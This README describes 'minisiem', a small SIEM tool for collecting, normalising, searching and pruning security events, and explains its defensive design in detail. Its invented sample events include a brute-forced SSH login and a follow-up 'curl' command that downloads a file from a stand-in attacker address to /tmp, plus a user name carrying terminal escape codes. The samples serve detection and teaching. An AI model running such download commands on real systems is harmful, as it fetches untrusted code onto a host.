# minisiem

A small SIEM (*security information and event management*): one place for the events of many programs. An attack is
often in more than one log. Somebody tries passwords on one server, logs in, downloads a program, and this program asks
for a strange name in the DNS. In four logs with four formats, nobody sees that this is one story.

Ready are: how an event looks, where it is stored, how to find it, when it is deleted, and how it is collected from log
files, syslog and other programs, also over HTTP with a key for each program. The other parts are in the
[roadmap](../../ROADMAP.md): Sigma rules, alerts and a dashboard.

```console
$ python tests/samples.py events.jsonl
$ minisiem add events.jsonl --db siem.sqlite3
minisiem: 'events.jsonl': 8 events stored
minisiem: 'events.jsonl': line 9: unknown field 'source.adress'
minisiem: 'events.jsonl': lines that are NOT stored: 1
$ minisiem search failed --where source.ip=198.51.100.7 --db siem.sqlite3 | jq -c '[."@timestamp"[11:19], ."user.name"]'
["08:14:07","deploy"]
["08:14:05","deploy"]
["08:14:03","root"]
["08:14:01","admin"]
```

All events here are invented. What happened on this server after the last attempt?

```console
$ minisiem search --where host.name=web01.example.com --since 2026-12-30T08:14:09Z --db siem.sqlite3 | jq -c .
{"@timestamp":"2026-12-30T08:15:02.500000Z","event.module":"auditd","event.category":["process"],"event.type":["start"],"host.name":"web01.example.com","user.name":"deploy","process.command_line":"curl -o /tmp/x http://203.0.113.9/x","process.pid":5120,"event.ingested":"2026-12-30T14:03:48.143732Z"}
{"@timestamp":"2026-12-30T08:14:09.000000Z","event.module":"sshd","event.category":["authentication"],"event.outcome":"success","host.name":"web01.example.com","source.ip":"198.51.100.7","source.port":40109,"user.name":"deploy","message":"Accepted password for deploy from 198.51.100.7 port 40109 ssh2","event.ingested":"2026-12-30T14:03:48.143611Z"}
```

He guessed the password of `deploy`, and less than a minute later, `deploy` downloaded a program.

## Install

```bash
cd projects/09-minisiem
python3 -m venv .venv && . .venv/bin/activate
pip install -e ".[dev]"
```

Python 3.11 or newer. SQLite comes with Python. To collect UDP, it needs Linux. Only `serve` needs other packages: FastAPI,
and uvicorn, which reads HTTP. I did not write this part myself, because small mistakes in a parser for HTTP are real attacks.

## Commands

| Command | What it does |
|---|---|
| `add FILE... --db DB` | Stores the events of a file, one JSON object in each line. Of each file, either all good lines are stored, or none |
| `collect --config FILE --db DB` | Reads log files and the network all the time, until Ctrl+C |
| `serve --db DB` | Takes events over HTTP from programs that have a key, until Ctrl+C |
| `key add NAME --db DB`, `key list`, `key revoke NAME` | Says who may use `serve` |
| `health --db DB` | Shows if every source of `collect` works |
| `search [WORD]... --db DB` | Prints the events that fit **all** conditions, the newest first |
| `prune --days N --db DB` | Deletes what arrived more than N days ago |

| Condition for `search` | Finds |
|---|---|
| `failed` | this word, anywhere in the event. `Failed` is the same |
| `'failed password'` | these words in this order |
| `'fail*'` | all words that begin like this |
| `--where source.ip=192.0.2.1` | events where this field has exactly this value |
| `--since 2026-12-30T08:00:00Z`, `--until ...` | a part of the time. A time always needs a zone (`Z` or `+05:00`) |

Exit codes: 0 everything is fine, 1 some lines are no events, or a source is not healthy, 2 usage error, 3 it did not work.

A question with a mistake is an error, and not "no such event". That would sound as if nothing had happened:

```console
$ minisiem search --where source.adress=203.0.113.9 --db siem.sqlite3
minisiem: unknown field 'source.adress'
```

## Collecting logs

A [settings file](examples/sources.toml) says what to read. Each source has a name, one of `file`, `udp` or `tcp`, and a
format: `syslog` for normal log lines, or `json` for events with the names below.

```toml
[server-log]
file = "server.log"
format = "syslog"
zone = "Asia/Karachi"    # for times without a zone, such as "Dec 30 13:14:01"

[network]
udp = 5514               # only a number: only programs on this computer can send
format = "syslog"
silent_minutes = 60      # "minisiem health" complains after one hour without an event

[programs]
tcp = 5515
format = "json"
```

Start it in one terminal, and send something from another one (this needs `bash`):

```console
$ touch server.log
$ minisiem collect --config examples/sources.toml --db siem.sqlite3
minisiem: [server-log] reading syslog from 'file server.log'
minisiem: [network] reading syslog from 'udp 127.0.0.1:5514'
minisiem: [programs] reading json from 'tcp 127.0.0.1:5515'
```

```console
$ echo 'Dec 30 13:14:01 web01 sshd[4120]: Failed password for root from 198.51.100.7 port 40101 ssh2' >> server.log
$ echo '<13>1 2026-12-30T08:14:05Z fw1 filter 7 - - blocked 198.51.100.7' > /dev/udp/127.0.0.1/5514
$ echo '{"@timestamp": "2026-12-30T08:14:09Z", "user.name": "root", "source.ip": "198.51.100.7"}' > /dev/tcp/127.0.0.1/5515
$ echo '{"@timestamp": "2026-12-30T08:14:09Z", "user": "root"}' > /dev/tcp/127.0.0.1/5515
$ minisiem search --db siem.sqlite3 | jq -c 'del(."event.ingested")'
{"@timestamp":"2026-12-30T08:14:09.000000Z","user.name":"root","source.ip":"198.51.100.7","minisiem.source":"programs","minisiem.sender":"127.0.0.1"}
{"@timestamp":"2026-12-30T08:14:05.000000Z","log.syslog.priority":13,"log.level":"notice","host.name":"fw1","process.name":"filter","process.pid":7,"message":"blocked 198.51.100.7","minisiem.source":"network","minisiem.sender":"127.0.0.1"}
{"@timestamp":"2026-12-30T08:14:01.000000Z","host.name":"web01","process.name":"sshd","process.pid":4120,"message":"Failed password for root from 198.51.100.7 port 40101 ssh2","minisiem.source":"server-log"}
$ minisiem health --db siem.sqlite3
SOURCE               STATE          STORED   REFUSED      LOST  LAST EVENT (UTC)      WHY
network              ok                  1         0         0  2026-12-30 18:14:41
programs             trouble             1         1         -  2026-12-30 18:14:41   unknown field 'user'
server-log           ok                  1         0         -  2026-12-30 18:14:41
```

The three times had three forms, and now they are the same. The fourth line had a wrong name, so its sender must be
repaired. `health` shows this, and ends with the exit code 1.

`host.name` is only what the sender says about itself. `minisiem.sender` is the address where it really came from (with UDP,
even this can be false).

### When the sources are faster than the database

All sources go through one buffer into the database. It has a limit of 32 MB. Without a limit, a flood would fill the memory,
and Linux would end the program. When the buffer is full, minisiem stops reading. This is called *back-pressure*:

| Source | What happens then | Lost? |
|---|---|---|
| `file` | It is read later | no |
| `tcp` | The buffer of Linux gets full too, and TCP tells the sender to wait | no |
| `udp` | UDP cannot say "wait", so Linux throws datagrams away | yes, and Linux counts them. `health` shows the number |

One loud source cannot cover the others: after each line, the next source has its turn. If the database is full or somebody
else is writing, everything waits, and goes on later.

### Files

minisiem reads a file like `tail -F`, but it remembers its place. The place is stored together with the events, in one
transaction. So even after `kill -9`, no line is missing, and no line is there twice.

`logrotate` gives the file a new name and begins a new one, sometimes more than once while minisiem waits. A place is not only
a position. It also has a hash of the 256 bytes in front of it. With this, minisiem finds the old file under its new name
(`auth.log.1`), reads its end, and then all newer files, one after the other.

If the file was emptied and there is no copy, this is `trouble` in `health`. An attacker does this to hide what he did. He
can empty the file on the server, but not what minisiem has already read.

### Syslog

Both formats are read, the old one (`Dec 30 08:14:01 web01 sshd[4120]: ...`) and the new one of RFC 5424. The old one has no year and
no zone. minisiem takes the newest year that is not in the future, and the `zone` in the settings, or the one of this computer.

**A message that fits no format is still an event.** The whole text is then the `message`. The sender could be a strange device, or an
attacker who tries to be invisible.

**A line break is dangerous.** Over TCP, most programs end a message with a line break. If one of them writes a text from an
attacker with a line break in it, he can write the next message as he likes. So there is a second way: the length is in front
(`83 <38>1 2026-...`). minisiem knows both. The first message decides for the whole connection, so nobody can change it later.
In `rsyslog`, it is `TCP_Framing="octet-counted"`, and in `syslog-ng`, it is the driver `syslog()`.

**Syslog has no password.** With only a number for the port, only this computer can send. For other addresses, `allow` is
necessary, or minisiem does not start:

```toml
[office]
tcp = "192.0.2.1:5514"
format = "syslog"
allow = ["192.0.2.10", "192.0.2.64/26"]
```

### Health

An attacker who is in can stop the log. For a normal tool, this looks like a quiet day. So silence has its own state:

| State | Meaning |
|---|---|
| `stopped` | `collect` has given no sign of life for one minute. Maybe it is not running, or cannot write. All other numbers are old |
| `failing` | It cannot be read now, for example because the file is gone |
| `silent` | It works, but there was no event for `silent_minutes` (normally one day) |
| `trouble` | In the last hour, something was refused or lost, or a file was emptied |
| `ok` | None of this |

If more than one is true, you see the first one. `collect` writes these numbers every 10 seconds, and with all events. Use the exit
code to send yourself a message, for example with cron.

I measured it on a small server with two processors:

| | |
|---|---|
| `file` or `tcp`, 100,000 lines | 15 seconds, 61 MB of memory. All are stored |
| `udp`, 100,000 datagrams, 5,000 each second | all are stored |
| `udp`, 100,000 datagrams at once (0.5 seconds) | 14,179 are stored, and 85,821 are counted as lost |

## Events over HTTP

Syslog has no password, no encryption, and no answer, so a program never knows if its event has arrived. With `serve`, every program
has its own key and gets an answer, and the way from other computers is always encrypted.

```console
$ (umask 077; minisiem key add web01 --db siem.sqlite3 > web01.key)
minisiem: this is the key of 'web01'. Nobody can see it a second time, so store it now
$ minisiem serve --db siem.sqlite3
minisiem: taking events at http://127.0.0.1:8514/v1/events
```

Then send the events from another terminal, one JSON object in each line. With `-H @<(...)`, the key is not in the list of
processes, which every user of the computer can read. (This needs `bash`.)

```console
$ send() {
    curl -H @<(echo "Authorization: Bearer $(cat web01.key)") -H 'Content-Type: application/x-ndjson' \
        --data-binary @"$1" http://127.0.0.1:8514/v1/events
}
$ send events.jsonl
{"stored":0,"error":"lines that are no events: 1","lines":[{"line":9,"error":"unknown field 'source.adress'"}]}
$ head -n 8 events.jsonl > events-good.jsonl
$ send events-good.jsonl
{"stored":8}
$ minisiem key list --db siem.sqlite3
KEY                        STORED  LAST EVENT (UTC)      CREATED (UTC)
web01                           8  2026-12-30 21:57:36   2026-12-30 21:57:33
```

**The answer 200 means that every event is on the disk. Every other answer means that nothing of this request is stored.** So
a program always knows what to do:

| Answer | Why | What the program should do |
|---|---|---|
| 200 | Everything is stored | Forget the events |
| 401 | No key, a wrong one, or a revoked one. It is always the same answer | Ask the owner of minisiem |
| 411, 415 | No `Content-Length`, or another type than `application/x-ndjson`, or compressed | It must be repaired |
| 413 | More than 1 MB or 1,000 lines | Send smaller parts |
| 422 | Some lines are no events. The answer has the first ten of them | Repair these lines, and send all again |
| 429 | More than `--per-minute` requests (normally 120) with this key | Wait as long as `Retry-After` says |
| 503 | The database is full, or another program is writing for a long time | Try it again later |

The checks are in the order of their price. Who has no key can only make minisiem calculate one hash and look for it. The limits
come next, and a body that is too large is refused before it is read. Only then, minisiem looks at the events.

### Keys

The database has only the SHA-256 of a key, so nobody can use a stolen database to send events. For a password, SHA-256 is much
too fast: an attacker can try billions of them in a second. But he only finds what people choose. A key has 256 random bits, and nobody
can try so many. A slow hash such as Argon2 would even help the attacker: every wrong key would cost us a lot of time.

`key revoke` works at once, also for a request that is on its way. The key is checked at the beginning, and a second time in
the same transaction that stores the events.

`minisiem.source` is the name of the key, for example `api:web01`. The sender cannot choose it. So if somebody steals this key and
sends false events, you know which ones: `minisiem search --where minisiem.source=api:web01`.

### Other computers

With only a port, only this computer can send. For all others, `serve` wants a certificate, because without encryption,
everybody on the way could read the key. It needs TLS 1.3.

```console
$ minisiem serve --listen 192.0.2.1:8514 --db siem.sqlite3
minisiem: other computers can reach 192.0.2.1, and everybody on the way could read the keys and the events. Use --tls-cert and --tls-key
```

### What uvicorn does not do

I read its code and tried it. Four things were missing or not what I wanted, and all four are in [`server.py`](src/minisiem/server.py):

| uvicorn alone | Now |
|---|---|
| It waits for ever for a client that sends nothing, or one byte in a minute (*Slowloris*) | A request and its answer have 60 seconds together |
| It believes the header `X-Forwarded-For` from this computer, so every program here could choose its own address | It is ignored |
| If a refused client sends more and more, it reads all of it for ever | This also ends after 60 seconds |
| One client can take all places | 100 connections, and not more than 20 from one address |

I measured it on a small server with two processors:

| | |
|---|---|
| 4 programs, 1,000 events in each request | 100,000 events in 10 seconds, 65 MB of memory |
| 4 programs, only one event in each request | 1,200 requests in a second |

In both cases, `--per-minute` was very high. With the normal limit, one key can send 2,000 events in a second.

## How an event looks

One program writes `rhost`, another one `src_ip`, and the third one `client`. A rule would have to know all of them. So
every event gets the same names, and they are not mine: they are a part of the
[Elastic Common Schema](https://www.elastic.co/docs/reference/ecs) 9.5, which many tools know. `{"source": {"ip": "192.0.2.1"}}` and
`{"source.ip": "192.0.2.1"}` are the same. Only `@timestamp` is necessary.

| Fields | What they can have |
|---|---|
| `@timestamp` | when it happened. Always stored in UTC |
| `event.kind`, `event.category`\*, `event.type`\*, `event.outcome` | only the words that ECS allows, such as `authentication` or `failure` |
| `source.ip`, `destination.ip`, `host.ip`\* | an IP address |
| `source.port`, `destination.port`, `process.pid`, `event.severity`, `http.response.status_code` | a whole number |
| `source.mac`, `destination.mac` | a MAC address, stored as `00-00-5E-00-53-AF` |
| `host.name`, `observer.name`, `source.domain`, `destination.domain`, `dns.question.name`, `url.domain` | a name, stored in small letters and without the last dot |
| `file.hash.sha256` | a SHA-256 hash |
| `message`, `tags`\*, `event.action`, `event.code`, `event.original`, `event.module`, `event.dataset`, `log.level`, `log.file.path`, `ecs.version` | text |
| `user.name`, `user.domain`, `user.target.name`, `network.transport`, `network.protocol` | text |
| `process.name`, `process.executable`, `process.command_line`, `process.parent.name`, `process.parent.executable`, `process.parent.command_line` | text |
| `file.name`, `file.path`, `registry.path`, `dns.question.type`, `http.request.method`, `url.original`, `url.path`, `user_agent.original` | text |
| `rule.id`, `rule.name`, `threat.tactic.name`\*, `threat.technique.id`\*, `threat.technique.name`\* | text |
| `labels.` and a name of your own | text. For everything that has no other field |
| `log.syslog.priority`, `log.syslog.procid`, `log.syslog.msgid` | a number from 0 to 191, and two texts |
| `event.ingested`, `minisiem.claimed_time`, `minisiem.cut`\*, `minisiem.source`, `minisiem.sender` | only minisiem writes these |

\* a list. One value without a list is fine too.

**The same thing always has the same form.** A server with IPv6 writes `::ffff:198.51.100.7` for the client `198.51.100.7`. If
both were stored as they are, one attacker would have two names, and a rule would count only a part of his attempts. In
the example above, the line of 08:14:07 had the long form.

**A wrong name or type is an error, a strange text never is.** Names and types come from the program that sends the
event. If they are wrong, somebody must repair this program. But a user name comes from the attacker. If a text
could be a reason to refuse an event, he would choose a text that makes his own event disappear. So:

| In a text | What minisiem does |
|---|---|
| a zero byte, half of a surrogate pair, wrong UTF-8 | stores `U+FFFD` in this place |
| more than 32,768 characters | cuts it, and writes the name of the field into `minisiem.cut` |
| terminal codes, quotation marks, SQL | keeps it. The output is JSON in ASCII, so nothing can reach the terminal |

**Two values for one field are an error.** Of `{"user.name": "root", "user.name": "bob"}`, Python takes the last value, and
other programs take the first one. An attacker can use this to show two programs two different users.

## Two times

An event has the time when it happened (`@timestamp`) and the time when it arrived (`event.ingested`). The sender chooses the first
one, and he can lie. minisiem writes the second one.

```console
$ minisiem search 'nothing to see' --db siem.sqlite3
{"@timestamp": "2026-12-30T14:03:48.143985Z", "event.module": "web", "source.ip": "203.0.113.9", "user.name": "root\ufffd\u001b[2J", "message": "nothing to see here", "event.ingested": "2026-12-30T14:03:48.143985Z", "minisiem.claimed_time": "2099-01-01T00:00:00.000000Z"}
```

This event said that it is from the year 2099. It would be the first line of every search, for the next 72 years. Nothing can
happen after it arrives, so it gets the time of its arrival, and the false time is in its own field. Five
minutes are allowed, because clocks are never exactly the same.

`prune` looks only at the time of arrival. With the other one, an attacker could send events from 1970, and they
would be deleted the same night.

## The database

One table has the events as JSON, and nobody can change them: a trigger refuses it. A second one is an index of all words
([FTS5](https://www.sqlite.org/fts5.html), a part of SQLite). It works like the index at the end of a book: for each word, it knows
the events. So SQLite does not have to read all of them.

**Deleted must mean gone.** Logs have names and addresses of people, and they may not be kept for ever. But `DELETE` only
marks the place as free, and the bytes stay in the file. SQLite has an option that writes zeros over them
(`secure_delete`). I switched it on, and the deleted name was still there: the index of all words does not
remove a word, it only writes down that it is deleted. After `optimize`, it is gone. One test stores a name, deletes it, and
looks for its bytes in all files.

**A full database refuses new events.** The limit is `--max-mb`, normally 10,000. It could also delete the oldest ones to make
room. But then, an attacker could wash away his traces with a flood of harmless events.

**One place for names in the SQL.** Values are always behind a `?`, so they can never become a part of the command. But SQL
has no `?` for the name of a field. So every name must be in the list of fields before it goes into the SQL.
FTS5 has a small language too (`NOT`, `NEAR`, `user:`), so every search word is put between quotation marks.

I measured it with 1,000,000 generated events (351 MB of JSON), on a small server with two processors:

| | |
|---|---|
| `add` | 130 seconds, 23 MB of memory. The database has 681 MB |
| `search` for a rare word, or for an address, a user or a computer | 0.1 seconds |
| `search` for a field without an index, such as `source.port` | 0.9 seconds |
| `search` for a word that is in all events | 2 seconds |
| `prune` of 532,398 events | 28 seconds. Others can write in between, and search all the time |

## Limits

- From a syslog line, it takes the time, the computer, the program and its number. What is inside of the message stays text:
  `source.ip` is empty for `Failed password for root from 198.51.100.7`. `loghunter` can read these messages, and the last task
  of this project connects them.
- `health` knows sources, and not computers. If ten servers send to one port and one of them is silent, nobody sees it. Give an
  important server its own port.
- With `tcp` in `collect`, there is no answer that an event is stored. What is still on the way when minisiem or the network stops
  is lost, and nobody counts it. Files and `serve` do not have this problem.
- With `serve`, an event can be there twice. If the connection breaks before the answer comes, the program cannot know if its events are
  stored, and must send them again. I killed `serve` six times with `kill -9` while it got 80,000 events: none was lost, and
  100 were there twice.
- One bad line stops its whole request. This cannot happen because of a text from an attacker, but because of a size: if he makes an
  event with more than 1 MB, it is refused with 413. The program that sends it should cut long texts.
- `health` does not know the programs that use `serve`. `key list` shows the last event of each, but nobody gives an alarm.
- A key says which program sends, and not which computer. Who has the key of `web01` can still write `db01` into `host.name`. Compare it
  with `minisiem.source`.
- All programs on this computer have the same address, so one of them can take all 20 places. From the network, somebody with many
  addresses can take all 100, also without a key.
- The counters for `--per-minute` are only in the memory, so they begin again when `serve` starts. A new certificate also
  needs a new start.
- UDP senders can lie about their address, so `allow` is a weak protection there. Nothing is encrypted. An allowed
  computer can also take all 100 places for connections.
- If somebody changes a log with an editor or `sed -i`, it is a new file, and all of its lines are stored again.
- A compressed old file (`.gz`) is not read. If it was compressed before minisiem saw its end, `health` says so.
- With `copytruncate`, `logrotate` itself loses the lines that come between its copy and its cut. In my test, these were 76 of
  20,000. No program can find them, so better use `create`.
- Links are not followed. Write the real path into the settings.
- Between two looks at a file, there is half a second. Somebody who deletes his line in this time has won.
- An unknown field is an error, so events of other ECS programs may need a small change before `add`.
- `add` stores a file again if you use it twice.
- A false time in the past is stored as it is, because old logs are normal. `--since` does not find such an event.
  `--where`, words, and a look at `event.ingested` still do.
- A search finds whole words or their beginning. `asswor` does not find `password`. A word can also be cut in two by an
  invisible character (`pass`, U+200B, `word`), and then `password` does not find it. A phrase can begin in one field and end in the next
  one.
- What was cut off from a long text cannot be found. An attacker can write 32,768 spaces in front of his command. But then,
  `--where minisiem.cut=process.command_line` finds him.
- `prune` trusts the clock of this computer. If the clock is ten years ahead, it deletes everything.
- `prune` cannot delete copies: a backup, a snapshot, or old blocks of an SSD. The file does not get smaller either, but
  the space is used again.
- Who can write to the file can also delete events, and create keys. Nothing is signed. Only the owner can read the database.
- It is made for one computer. SQLite in this mode (WAL) does not work on a network drive.

## Tests

```bash
../../scripts/check.sh 09-minisiem
```

The tests kill the program while it writes, fill the database, write from two sides at the same time, and look for deleted
names in the bytes of the files. One test compares 300 searches with a simple loop over all events. It found a real
mistake: words with an accent could not be found if they were in a list, because SQLite returned `caf\u00e9` for `café`.

For the collectors, I used the real programs `logger`, `rsyslog`, `syslog-ng` and `logrotate`. `rsyslog` wrote 20,000 lines, `logrotate` changed
the file 12 times, and I killed minisiem 17 times with `kill -9`. After this, every line was there exactly once. The tests of this project do the same
with a small copy of `logrotate`, because these programs are not on every computer.

For `serve`, the tests start the real server and attack it: with slow clients, with two lengths in one request, with keys that are
revoked in the middle, and with a full or locked database. Without the four changes in `server.py`, eight of these tests fail. Outside of
the tests, I also sent 1,500 requests with random damage over TLS, and killed the program with `kill -9` while it was storing.

I also broke the code in small ways, to see if a test notices. For `serve`, they noticed 426 of 477. For the collectors, it was 662 of 746, and then I
added tests for the real gaps. Before, I did the same with the first part, in 766 small ways. 665 are noticed. In the first run, it was 640 of 773, and some of the
others were real gaps, for example a database that is only half created. What is left are mostly texts of messages, default values, and changes
that make no difference. And 116,000 events with random damage or hostile text did not crash it, and no event was refused because of a text.
I also compared all names, types and allowed words with the official list of ECS 9.5 (the package `@elastic/ecs`). The tests do not do this,
because they never use the network.
